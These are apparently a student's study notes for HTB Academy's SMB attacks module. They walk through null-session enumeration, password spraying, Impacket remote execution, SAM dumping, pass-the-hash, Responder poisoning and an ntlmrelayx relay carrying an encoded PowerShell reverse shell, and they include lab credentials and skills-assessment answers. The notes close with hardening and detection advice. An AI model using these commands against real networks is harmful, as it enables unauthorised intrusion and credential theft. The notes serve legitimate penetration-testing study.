---
tags:
  - cpts
  - smb
  - common-services
  - lateral-movement
  - ntlm-relay
  - pass-the-hash
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🔓 SMB (Server Message Block) Attacks

> [!ABSTRACT] Overview
> This document covers **exploitation techniques** against SMB services, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. SMB attacks can lead to **remote code execution, credential theft, lateral movement, and complete system compromise**.
> 
> > *"To attack an SMB Server, we need to understand its implementation, operating system, and which tools we can use to abuse it. We can abuse misconfiguration or excessive privileges, exploit known vulnerabilities or discover new vulnerabilities."*

---

## 🏗️ SMB Attack Methodology

> [!INFO] Attack Chain & Key Vectors
> **Attack Chain Overview:**
> ```text
> Service Discovery → Misconfiguration Analysis → Authentication Attacks → Privilege Escalation → Lateral Movement
> ```
> 
> **Key Attack Vectors:**
> - **Anonymous Authentication** (Null Sessions)
> - **Brute Force & Password Spraying**
> - **Remote Code Execution** (PsExec, SMBExec, atexec)
> - **Credential Extraction** (SAM Database)
> - **Pass-the-Hash Attacks**
> - **Forced Authentication** (Responder, NTLM Relay)

---

## 📍 Service Discovery & Enumeration

> [!EXAMPLE] Basic SMB Scanning
> ```bash
> # Target ports 139 (NetBIOS) and 445 (SMB)
> sudo nmap 10.129.14.128 -sV -sC -p139,445
> ```
> 
> **Expected output:**
> ```text
> PORT    STATE SERVICE     VERSION
> 139/tcp open  netbios-ssn Samba smbd 4.6.2
> 445/tcp open  netbios-ssn Samba smbd 4.6.2
> ```

> [!CHECK] Key Information to Extract
> - **SMB Version:** Samba (Linux) vs. Windows SMB.
> - **Hostname:** NetBIOS name extraction.
> - **Operating System:** Linux/Windows detection via OS guessing/scripts.
> - **Message Signing:** Is SMB signing required, enabled, or disabled? (Crucial for NTLM Relay).
> - **SMB Dialect:** Supported protocol versions (SMBv1, SMBv2, SMBv3).

---

## 🔓 Misconfiguration Attacks

### 1. Anonymous Authentication (Null Sessions)

> [!ATTENTION] Target: SMB servers that don't require authentication
> **File Share Enumeration:**
> ```bash
> # List shares with null session
> smbclient -N -L //10.129.14.128
> ```
> 
> **Permission Analysis:**
> ```bash
> # Check permissions for each share
> smbmap -H 10.129.14.128
> ```
> 
> **Directory Browsing & File Transfer:**
> ```bash
> # Browse directories recursively
> smbmap -H 10.129.14.128 -r notes
> 
> # Download files
> smbmap -H 10.129.14.128 --download "notes\note.txt"
> 
> # Upload files (if WRITE permissions exist)
> smbmap -H 10.129.14.128 --upload test.txt "notes\test.txt"
> ```

### 2. RPC Exploitation

> [!EXAMPLE] Null Session RPC Access
> ```bash
> # Connect with null session
> rpcclient -U'%' 10.10.110.17
> 
> # Common enumeration commands
> rpcclient $> enumdomusers     # List domain users
> rpcclient $> enumdomgroups    # List domain groups  
> rpcclient $> querydominfo     # Domain information
> rpcclient $> lookupnames      # Name resolution
> ```
> *Advanced RPC Operations can include changing user passwords, creating new domain users, creating shared folders, and modifying system attributes if sufficient privileges are granted.*

### 3. Automated Enumeration

> [!EXAMPLE] Enum4linux-ng
> ```bash
> # Comprehensive SMB enumeration
> ./enum4linux-ng.py 10.10.11.45 -A -C
> ```
> *Information gathered includes Workgroup/Domain name, Users, OS info, Groups, Shares, and Password policy.*

---

## ⚔️ Protocol Specific Attacks

### 1. Brute Force & Password Spraying

> [!CAUTION] WARNING: Account Lockouts
> Brute forcing can lock accounts. Always use **password spraying** and check the lockout policy first!
> **Best Practices:** 2-3 password attempts max, 30-60 minute delays between attempts.

> [!EXAMPLE] Password Spraying with CrackMapExec (NetExec)
> ```bash
> # Password spray against single target
> crackmapexec smb 10.10.110.17 -u /tmp/userlist.txt -p 'Company01!' --local-auth
> 
> # Expected output for success
> SMB    10.10.110.17  445  WIN7BOX  [+] WIN7BOX\jurena:Company01! (Pwn3d!)
> ```

### 2. Metasploit SMB Login Scanner

> [!EXAMPLE] Metasploit Brute Force
> ```bash
> msfconsole -q
> use auxiliary/scanner/smb/smb_login
> 
> set rhosts 10.129.167.224
> set SMBUSER jason
> set PASS_FILE ./pws.list
> set stop_on_success true
> run
> ```

---

## 💻 Remote Code Execution

### 1. PsExec Family Tools (Impacket)

> [!EXAMPLE] Impacket RCE Tools
> ```bash
> # Basic RCE with valid credentials (Deploys service to admin$ share)
> impacket-psexec administrator:'Password123!'@10.10.110.17
> 
> # SMBExec - Doesn't use RemComSvc, uses temporary services
> impacket-smbexec administrator:'Password123!'@10.10.110.17
> 
> # AtExec - Uses the Windows Task Scheduler
> impacket-atexec administrator:'Password123!'@10.10.110.17 "whoami"
> ```

### 2. CrackMapExec (NetExec) RCE

> [!EXAMPLE] CME Command Execution
> ```bash
> # Execute single command via SMBExec method
> crackmapexec smb 10.10.110.17 -u Administrator -p 'Password123!' -x 'whoami' --exec-method smbexec
> 
> # Execute PowerShell commands
> crackmapexec smb 10.10.110.17 -u Administrator -p 'Password123!' -X 'Get-Process'
> 
> # Execute across multiple targets (Subnet)
> crackmapexec smb 10.10.110.0/24 -u Administrator -p 'Password123!' -x 'whoami'
> ```

---

## 🏷️ Credential Extraction & Lateral Movement

### 1. SAM Database Extraction

> [!EXAMPLE] Dumping Local Hashes
> ```bash
> # Extract local password hashes
> crackmapexec smb 10.10.110.17 -u administrator -p 'Password123!' --sam
> ```
> **Example output:**
> ```text
> SMB  10.10.110.17  445  WIN7BOX  [+] Dumping SAM hashes
> SMB  10.10.110.17  445  WIN7BOX  Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
> SMB  10.10.110.17  445  WIN7BOX  jurena:1001:aad3b435b51404eeaad3b435b51404ee:209c6174da490caeb422f3fa5a7ae634:::
> ```

### 2. Pass-the-Hash (PtH) Attacks

> [!EXAMPLE] Authenticating with NTLM Hashes
> ```bash
> # Authenticate using NTLM hash instead of password
> crackmapexec smb 10.10.110.17 -u Administrator -H 2B576ACBE6BCFDA7294D6BD18041B8FE
> 
> # PtH with Impacket tools
> impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe administrator@10.10.110.17
> ```

### 3. Logged-on Users Enumeration

> [!EXAMPLE] Finding Active Sessions
> ```bash
> # Find logged-on users across network for lateral movement targeting
> crackmapexec smb 10.10.110.0/24 -u administrator -p 'Password123!' --loggedon-users
> ```

---

## 🕸️ Forced Authentication Attacks

### 1. Responder - LLMNR/NBT-NS Poisoning

> [!INFO] Attack Scenario
> 1. User mistypes share name: `\\mysharefoder\` instead of `\\mysharedfolder\`.
> 2. DNS resolution fails.
> 3. Machine sends LLMNR/NBT-NS multicast query.
> 4. Responder responds with attacker IP.
> 5. Victim connects to fake SMB server.
> 6. **NetNTLMv2 hash is captured.**

> [!EXAMPLE] Setup & Execution
> ```bash
> # Start Responder on interface
> sudo responder -I ens33
> ```
> 
> **Captured Credentials Example:**
> ```text
> [SMB] NTLMv2-SSP Client   : 10.10.110.17
> [SMB] NTLMv2-SSP Username : WIN7BOX\demouser
> [SMB] NTLMv2-SSP Hash     : demouser::WIN7BOX:997b18cc61099ba2:3CC46296B0CCFC7A231D918AE1DAE521:...
> ```

### 2. Hash Cracking

> [!EXAMPLE] Cracking NetNTLMv2
> ```bash
> # Crack NetNTLMv2 with hashcat (Mode 5600)
> hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
> ```

### 3. NTLM Relay Attacks

> [!ATTENTION] Prerequisites for NTLM Relay
> - **SMB Signing must be disabled** (or not required) on the target.
> - The relayed user must have administrative privileges on the target (for RCE/SAM dumping).

> [!EXAMPLE] Setup NTLM Relay
> ```bash
> # 1. Disable SMB in Responder config to free up port 445
> sudo sed -i 's/SMB = On/SMB = Off/g' /etc/responder/Responder.conf
> sudo responder -I ens33
> 
> # 2. Setup relay to target
> impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.110.146
> ```

> [!EXAMPLE] Advanced Relay with Command Execution
> ```bash
> # Execute PowerShell reverse shell via relay
> impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.220.146 \
> -c 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0...'
> 
> # Result: NT AUTHORITY\SYSTEM shell on the target!
> ```

---

## 📝 Skills Assessment Examples

> [!SUCCESS] Example 1: Share Discovery
> **Task:** Find shared folder with READ permissions.
> ```bash
> enum4linux 10.129.203.6
> # Look for share mappings: //10.129.203.6/GGJ    Mapping: OK, Listing: OK
> ```
> **Answer:** `GGJ`

> [!SUCCESS] Example 2: Password Brute Force
> **Task:** Find password for username "jason".
> ```bash
> # Metasploit brute force (smb_login)
> # Result: [+] 10.129.167.224:445 - Success: '.\jason:34c8zuNBo91!@28Bszh'
> ```

> [!SUCCESS] Example 3: SSH Key Extraction
> **Task:** Login via SSH and find flag.
> ```bash
> # Access SMB share with found credentials
> smbclient -U jason //10.129.137.91/GGJ
> smb: \> get id_rsa
> 
> # Set permissions and connect
> chmod 600 id_rsa
> ssh -i id_rsa jason@10.129.137.91
> cat flag.txt
> ```

---

## 🛡️ Defense & Mitigation

> [!CHECK] SMB Security Hardening
> - **Disable SMBv1:** It is obsolete and highly vulnerable (EternalBlue).
> - **Enable SMB Signing:** Make it mandatory to prevent NTLM Relay attacks.
> - **Restrict Anonymous Access:** Disable Null Sessions and anonymous share enumeration.
> - **Implement Strong Authentication:** Enforce MFA and complex password policies.
> - **Network Segmentation:** Restrict SMB (445) traffic between workstations and non-essential servers via Windows Firewall.

> [!INFO] Detection Strategies
> - **Monitor failed authentication attempts:** Event ID 4625.
> - **Alert on suspicious SMB connections:** Especially lateral movement between workstations.
> - **Track administrative share access:** Monitor access to `C$`, `ADMIN$`, `IPC$`.
> - **Log RPC operations:** Detect unusual `rpcclient` or `sc.exe` activity.
> - **Detect LLMNR/NBT-NS traffic:** Alert on multicast name resolution requests.

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> - **Null Sessions:** Always check for anonymous access to SMB shares and RPC endpoints; they often leak user lists and password policies.
> - **Password Spraying:** Use CrackMapExec (NetExec) with `--local-auth` and respect lockout policies.
> - **RCE:** Impacket's `psexec`, `smbexec`, and `atexec` are the gold standards for remote command execution over SMB.
> - **Lateral Movement:** Dump the SAM database for local hashes and use Pass-the-Hash (PtH) to pivot.
> - **Forced Auth:** If SMB signing is disabled, combine Responder (LLMNR poisoning) with `ntlmrelayx` to capture and relay NetNTLMv2 hashes for instant SYSTEM shells.
> - **Defense:** Enforce SMB Signing and disable LLMNR/NBT-NS to neutralize the most common SMB attack vectors.